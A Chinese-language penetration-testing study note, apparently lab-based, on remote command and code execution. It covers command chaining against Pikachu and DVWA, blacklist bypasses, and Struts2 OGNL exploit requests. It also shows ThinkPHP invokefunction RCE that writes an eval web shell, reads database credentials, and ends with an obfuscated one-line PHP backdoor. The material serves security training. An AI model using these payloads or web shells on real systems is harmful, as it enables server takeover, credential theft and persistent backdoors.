# 命令执行的原理

`远程系统命令执行` 

**一般出现这种漏洞，是因为应用系统从设计上需要给用户提供指定的远程命令操作的接口 比如我们常见的路由器、防火墙、入侵检测等设备的web管理界面上 一般会给用户提供一个ping操作的web界面，用户从web界面输入目标IP，提交后，后台会对该IP地址进行一次ping测试，并返回测试结果。 而，如果，设计者在完成该功能时，没有做严格的安全控制，则可能会导致攻击者通过该接口提交“意想不到”的命令，从而让后台进行执行，从而控制整个后台服务器  现在很多的甲方企业都开始实施自动化运维,大量的系统操作会通过"自动化运维平台"进行操作。 在这种平台上往往会出现远程系统命令执行的漏洞,不信的话现在就可以找你们运维部的系统测试一下,会有意想不到的"收获"**

 `远程代码执行` 

**同样的道理,因为需求设计,后台有时候也会把用户的输入作为代码的一部分进行执行,也就造成了远程代码执行漏洞。 不管是使用了代码执行的函数,还是使用了不安全的反序列化等等。**

**因此，如果需要给前端用户提供操作类的API接口，一定需要对接口输入的内容进行严格的判断，比如实施严格的白名单策略会是一个比较好的方法。**

`rce_ping.php`

```php
<?php
......
$PIKA_ROOT_DIR =  "../../";
include_once $PIKA_ROOT_DIR . 'header.php';
//header("Content-type:text/html; charset=gbk");
$result='';
if(isset($_POST['submit']) && $_POST['ipaddress']!=null){
    $ip=$_POST['ipaddress'];
//     $check=explode('.', $ip);可以先拆分，然后校验数字以范围，第一位和第四位1-255，中间两位0-255
    if(stristr(php_uname('s'), 'windows')){
//         var_dump(php_uname('s'));
        $result.=shell_exec('ping '.$ip);//直接将变量拼接进来，没做处理
    }else {
        $result.=shell_exec('ping -c 4 '.$ip);
    }
}
?>
....
```

> 一句话总结：命令执行原理：设计者在编写代码时没有做严格的安全控制，导致攻击者通过接口或相关参数提交“意想不到”的命令，从而让后台进行执行，从而控制整个后台服务器 。(  `参数给变量未经过滤`  )

------

# 命令执行一般出现那些地方

`只要带参数的地方都可能出现命令执行漏洞`

`常见的路由器、防火墙、入侵检测、自动化运维平台`

------

# 如何挖命令执行漏洞

**`（1）`执行系统命令: assert,system,passthru,exec,pcntl_exec,shell_exec,popen,proc_open,``(反单引号）**
**`（2）`代码执行与加密: eval, assert, call_user_func,base64_decode, gzinflate, gzuncompress, gzdecode, str_rot13**
**`（3）`文件包含与生成: require, require_once, include, include_once, file_get_contents, file_put_contents, fputs, fwrite**
**`（4）`.htaccess: SetHandler, auto_prepend_file, auto_append_file**

------

# 命令执行测试方法

`&`**两个都执行**

```cmd
ping 127.0.0.1 & ipconfig /all
```

![1748247465931](images/1748247465931.png)



`&&`**两个都执行**

```cmd
ping 127.0.0.1 && ipconfig /all
```



![1748247495081](images/1748247495081.png)



`|`**执行后面的**

```cmd
ping 127.0.0.1 | ipconfig /all
```

![1748247545636](images/1748247545636.png)



`||`**执行前面的**

```cmd
ping 127.0.0.1 || ipconfig /all
```

![1748247581527](images/1748247581527.png)

------

# Pikachu-master RCE 案例

## (1)远程命令执行

`payload`

```cmd
ping 127.0.0.1 && ipconfig
```

![1748247765235](images/1748247765235.png)



## (2)远程代码执行

`payload`

```php
system('net user');
```

![1748247848254](images/1748247848254.png)

------

# DVWA RCE 绕过案例

## medium：

```php
<?php
if( isset( $_POST[ 'Submit' ]  ) ) {
    // Get input
    $target = $_REQUEST[ 'ip' ];
    // Set blacklist
    $substitutions = array(
        '&&' => '',  # &&被替换为空
        ';'  => '',  # ;被替换为空
    );
    // Remove any of the charactars in the array (blacklist).
    $target = str_replace( array_keys( $substitutions ), $substitutions, $target );
    // Determine OS and execute the ping command.
    if( stristr( php_uname( 's' ), 'Windows NT' ) ) {
        // Windows
        $cmd = shell_exec( 'ping  ' . $target );
    }
    else {
        // *nix
        $cmd = shell_exec( 'ping  -c 4 ' . $target );
    }
    // Feedback for the end user
    echo "<pre>{$cmd}</pre>";
}
?>
```

> `&&`被替换了，但是`&`和`|`,`||`没有，使用`&`或者`||`可过

`payload`

```cmd
127.0.0.1 & whoami
```



![1748255702536](images/1748255702536.png)



## high：

```php
<?php
if( isset( $_POST[ 'Submit' ]  ) ) {
    // Get input
    $target = trim($_REQUEST[ 'ip' ]);
    // Set blacklist
    $substitutions = array(
        '&'  => '',
        ';'  => '',
        '| ' => '',  # 这里多了个空格
        '-'  => '',
        '$'  => '',
        '('  => '',
        ')'  => '',
        '`'  => '',
        '||' => '',
    );
    // Remove any of the charactars in the array (blacklist).
    $target = str_replace( array_keys( $substitutions ), $substitutions, $target );
    // Determine OS and execute the ping command.
    if( stristr( php_uname( 's' ), 'Windows NT' ) ) {
        // Windows
        $cmd = shell_exec( 'ping  ' . $target );
    }
    else {
        // *nix
        $cmd = shell_exec( 'ping  -c 4 ' . $target );
    }
    // Feedback for the end user
    echo "<pre>{$cmd}</pre>";
}
?>
```

> 这次的过滤很刁钻，但是“| ”这里多了一个空格，利用这个空格绕过

`payload`

```cmd
127.0.0.1 ||  ipconfig  #多了个空格
```

![1748256069235](images/1748256069235.png)



## impossible：

```php
<?php
if( isset( $_POST[ 'Submit' ]  ) ) {
    // Check Anti-CSRF token
    checkToken( $_REQUEST[ 'user_token' ], $_SESSION[ 'session_token' ], 'index.php' );
    // Get input
    $target = $_REQUEST[ 'ip' ];
    $target = stripslashes( $target );  # 去除字符串反斜杠
    // Split the IP into 4 octects
    $octet = explode( ".", $target );  # 切割输入的ip，分成四部分 
    // Check IF each octet is an integer
    if( ( is_numeric( $octet[0] ) ) && ( is_numeric( $octet[1] ) ) && ( is_numeric( $octet[2] ) ) && ( is_numeric( $octet[3] ) ) && ( sizeof( $octet ) == 4 ) ) {  # 判断每部分是否为数字并且是否只有4部分
        // If all 4 octets are int's put the IP back together.
        $target = $octet[0] . '.' . $octet[1] . '.' . $octet[2] . '.' . $octet[3];

        // Determine OS and execute the ping command.
        if( stristr( php_uname( 's' ), 'Windows NT' ) ) {
            // Windows
            $cmd = shell_exec( 'ping  ' . $target );
        }
        else {
            // *nix
            $cmd = shell_exec( 'ping  -c 4 ' . $target );
        }
        // Feedback for the end user
        echo "<pre>{$cmd}</pre>";
    }
    else {
        // Ops. Let the user name theres a mistake
        echo '<pre>ERROR: You have entered an invalid IP.</pre>';
    }
}
// Generate Anti-CSRF token
generateSessionToken();
?>
```

> 非常严格，无法绕过，对输入的内容用"."分割，判断是否为四部分，并且只接收数字

------

# 其他语言的命令执行函数（了解一下）

## Java 命令执行

```java
Runtime.getRuntime().exec
ProcessBuilder builder = new ProcessBuilder("ls", "-l")
```

## Python 命令执行

```python
exit_code = os.system("ls -l")
result = subprocess.run(["ls", "-l"], capture_output=True, text=True)
subprocess.Popen() 
```

## Go 命令执行

```Go
cmd := exec.Command("ls", "-l")
```

------

# struts2命令执行漏洞`<面试>`

`s2-005`、`s2-009`、`s2-013`、`s2-016`、`s2-019`、`devmode`、`s2-032`、`s2-037`、`s2-045`、`s2-048`、`s2-052`、`s2-057`

> **这个框架银行使用比较多，小企业不怎么使用**

![1748257514821](images/1748257514821.png)

`面试题`**struts2特征有哪些？** **-->** **结尾出现`.action`/`.do`**



## 漏洞利用工具

![1748257778664](images/1748257778664.png)

![1748257967935](images/1748257967935.png)

![1748258017464](images/1748258017464.png)

> 工具有很多，天融信的全面一点
>
> 使用起来点点点就行了

![1748258419333](images/1748258419333.png)

![1748258515777](images/1748258515777.png)

![1748258543905](images/1748258543905.png)

```http
POST /struts2-showcase/showcase.action HTTP/1.0
Accept: application/x-shockwave-flash, image/gif, image/x-xbitmap, image/jpeg, image/pjpeg, application/vnd.ms-excel, application/vnd.ms-powerpoint, application/msword, */*
Content-Type: %{(#fuck='multipart/form-data').(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#_memberAccess?(#_memberAccess=#dm):((#container=#context['com.opensymphony.xwork2.ActionContext.container']).(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class)).(#ognlUtil.getExcludedPackageNames().clear()).(#ognlUtil.getExcludedClasses().clear()).(#context.setMemberAccess(#dm)))).(#cmd='whoami').(#iswin=  (@java.lang.System@getProperty('os.name').toLowerCase().contains('win'))).(#cmds=(#iswin?{'cmd.exe','/c',#cmd}:{'/bin/bash','-c',#cmd})).(#p=new java.lang.ProcessBuilder(#cmds)).(#p.redirectErrorStream(true)).(#process=#p.start()).(#ros=(@org.apache.struts2.ServletActionContext@getResponse().getOutputStream())).(@org.apache.commons.io.IOUtils@copy(#process.getInputStream(),#ros)).(#ros.flush())}
User-Agent: Mozilla/4.0 (compatible; MSIE 6.0; Windows NT 5.1; SV1; .NET CLR 2.0.50727; MAXTHON 2.0)
Host: 10.0.0.101:8080
Content-Length: 0
```

## struts2流量特征

`#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS`

`#_memberAccess?(#_memberAccess=#dm)`

`@org.apache.struts2`



## S2-048漏洞复现

`http://10.0.0.101:8080/struts2-showcase/integration/saveGangster.action`

![1748260476316](images/1748260476316.png)

![1748260500953](images/1748260500953.png)

> WireShark抓包

![1748260753777](images/1748260753777.png)

> 追踪TCP流

`request`

```http
POST /struts2-showcase/integration/saveGangster.action HTTP/1.1
connection: close
user-agent: Mozilla/4.0 (compatible; MSIE 6.0; Windows NT 5.1; SV1)
Charsert: GB2312
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryAnmUgTEhFhOZpr9z
Cache-Control: no-cache
Pragma: no-cache
Host: 10.0.0.101:8080
Accept: text/html, image/gif, image/jpeg, *; q=.2, */*; q=.2
Content-Length: 1021

------WebKitFormBoundaryAnmUgTEhFhOZpr9z
Content-Disposition: form-data; name="pocfile"; filename="%{(#nike='multipart/form-data').(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#_memberAccess?(#_memberAccess=#dm):((#container=#context['com.opensymphony.xwork2.ActionContext.container']).(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class)).(#ognlUtil.getExcludedPackageNames().clear()).(#ognlUtil.getExcludedClasses().clear()).(#context.setMemberAccess(#dm)))).(#cmd='net user').(#iswin=(@java.lang.System@getProperty('os.name').toLowerCase().contains('win'))).(#cmds=(#iswin?{'cmd.exe','/c',#cmd}:{'/bin/bash','-c',#cmd})).(#p=new java.lang.ProcessBuilder(#cmds)).(#p.redirectErrorStream(true)).(#process=#p.start()).(#ros=(@org.apache.struts2.ServletActionContext@getResponse().getOutputStream())).(@org.apache.commons.io.IOUtils@copy(#process.getInputStream(),#ros)).(#ros.flush())}.b"
Content-Type: application/octet-stream

tdwefewwe
------WebKitFormBoundaryAnmUgTEhFhOZpr9z--

```

> payload插在post包里了

`response`

```html
HTTP/1.1 200 OK
Server: Apache-Coyote/1.1
Transfer-Encoding: chunked
Date: Mon, 26 May 2025 11:56:56 GMT
Connection: close

1cb

\\OLDBOY ..........

-------------------------------------------------------------------------------
$darkmoon                1212                     123                      
321                      admin                    Administrator            
ASPNET                   Guest                    IUSR_OLDBOY              
IWAM_OLDBOY              oldboy                   oldboy23                 
SUPPORT_388945a0         
..............
```



## S2-057漏洞复现

> （需要参数`alwaysSelectFullNamespace`被设置为`true`)
>
> 注意事项：
> 首先在`struts.xml`配置文件添加`<constant name="struts.mapper.alwaysSelectFullNamespace" value="true" />`
> 其次修改配置文件`struts-actionchaining.xml` 删掉`namespace`属性，或使用了通配符*
> 最后把`type="chain"`改成`type="redirectAction"`

`payload`**http://10.0.0.101:8080/struts2-showcase/actionChain2.action**

![1748262053398](images/1748262053398.png)

> WireShark TPC流

```http
POST /struts2-showcase/actionChain2.action HTTP/1.1
Connection: close
User-Agent: Java/1.8.0_291
Host: 10.0.0.101:8080
Accept: text/html, image/gif, image/jpeg, *; q=.2, */*; q=.2
Content-type: application/x-www-form-urlencoded
Content-Length: 270

username=111&password=%25%7b%23response%3d%23context.get%28%22com.opensymphony.xwork2.dispatcher.HttpServletResponse%22%29.getWriter%28%29%2c%23response.print%28%22web%22%29%2c%23response.println%28%2288888888%22%29%2c%23response.flush%28%29%2c%23response.close%28%29%7dHTTP/1.1 200 OK
Server: Apache-Coyote/1.1
Set-Cookie: JSESSIONID=079E64514E65C777760D8F5A241644F2; Path=/struts2-showcase/; HttpOnly
Content-Type: text/html;charset=ISO-8859-1
Transfer-Encoding: chunked
Date: Mon, 26 May 2025 12:33:25 GMT
Connection: close
```

------

# ThinkPHP命令执行漏洞`<面试>`

**version --> 5.0.22**

![1748263121747](images/1748263121747.png)

`如何识别thinkphp框架？--> 报错出现笑脸 :)`



## 远程命令执行

`payload`

```bash
http://10.0.0.101:99/thinkphp/public/index.php?s=index/think\app/invokefunction&function=call_user_func_array&vars[0]=system&vars[1][]=whoami
```

![1748265374429](images/1748265374429.png)





## 写一句话木马

`payload`

```bash
http://10.0.0.101:99/thinkphp/public/index.php?s=/index/\think\app/invokefunction&function=call_user_func_array&vars[0]=file_put_contents&vars[1][]=shell.php&vars[1][]=<?php @eval($_POST[1]);?>
```

![1748265503503](images/1748265503503.png)

![1748265544456](images/1748265544456.png)

> AntSword连接

![1748265668528](images/1748265668528.png)

![1748265687798](images/1748265687798.png)

> 自己挖掘了几个漏洞，网上公开的的PoC还有很多



## ThinkPHP漏洞利用工具

![1748267104760](images/1748267104760.png)

```bash
[+] http://10.0.0.101:99/thinkphp/public/index.php 的检测结果如下：
=====================================================================
[-] 目标不存在tp5_debug_index_ids_sqli漏洞
[-] 目标不存在tp5_construct_code_exec_4漏洞
[-] 目标不存在tp5_construct_debug_rce漏洞
[-] 目标不存在tp5_method_filter_code_exec漏洞
[-] 目标不存在tp5_request_input_rce漏洞
#[+] 目标存在tp5_invoke_func_code_exec_1漏洞
#[+] 目标存在tp5_construct_code_exec_1漏洞
[-] 目标不存在tp5_index_showid_rce漏洞
[-] 目标不存在tp2_lite_code_exec漏洞
[-] 目标不存在tp6_session_file_write漏洞
#[+] 目标存在tp5_construct_code_exec_2漏洞
#[+] 目标存在tp5_dbinfo_leak漏洞, payload:
      http://10.0.0.101:99/thinkphp/public/index.php?s=index/think\config/get&name=database.hostname
      hostname: 127.0.0.1, hostport: 3306, database: 3306, username: thinkphp, password: root
[-] 目标不存在tp_view_recent_xff_sqli漏洞
[-] 目标不存在tp5_driver_display_rce漏洞
[-] 目标不存在tp_checkcode_time_sqli漏洞
[-] 目标不存在tp_cache漏洞
#[+] 目标存在tp5_file_include漏洞, payload: 
      http://10.0.0.101:99/thinkphp/public/index.php?s=index/\think\Lang/load&file=C:\windows\win.ini
[-] 目标不存在tp5_construct_code_exec_3漏洞
[-] 目标不存在tp5_templalte_driver_rce漏洞
[-] 目标不存在tp5_invoke_func_code_exec_2漏洞
[-] 目标不存在tp5_index_construct_rce漏洞
[-] 目标不存在tp_pay_orderid_sqli漏洞
[-] 目标不存在tp_update_sql漏洞
[-] 目标不存在tp5_session_include漏洞
[-] 目标不存在tp_multi_sql_leak漏洞
```

> 简单测试两个

`payload`

> 读数据库密码

```bash
http://10.0.0.101:99/thinkphp/public/index.php?s=index/think\config/get&name=database.password
#换成database.hostname/username等也可读取不同的敏感信息
```

![1748267627634](images/1748267627634.png)



`payload`

> 读OS配置信息

```bash
http://10.0.0.101:99/thinkphp/public/index.php?s=index/\think\Lang/load&file=C:\windows\win.ini
```

![1748267487888](images/1748267487888.png)

```diff
; for 16-bit app support [fonts] [extensions] [mci extensions] [files] [Mail] MAPI=1 [MCI Extensions.BAK] aif=MPEGVideo aifc=MPEGVideo aiff=MPEGVideo asf=MPEGVideo asx=MPEGVideo au=MPEGVideo m1v=MPEGVideo m3u=MPEGVideo mp2=MPEGVideo mp2v=MPEGVideo mp3=MPEGVideo mpa=MPEGVideo mpe=MPEGVideo mpeg=MPEGVideo mpg=MPEGVideo mpv2=MPEGVideo snd=MPEGVideo wax=MPEGVideo wm=MPEGVideo wma=MPEGVideo wmv=MPEGVideo wmx=MPEGVideo wpl=MPEGVideo wvx=MPEGVideo
```



> 工具使用也比较简单，点点点就行了，可以执行命令，可以getShell

![1748267948587](images/1748267948587.png)

> 一句话木马变种

```php
<?php $a="~+d()"^"!{+{}";@$b=base64_decode(${$a}["a"]);eval("".$b);?>
```

![1748267982430](images/1748267982430.png)

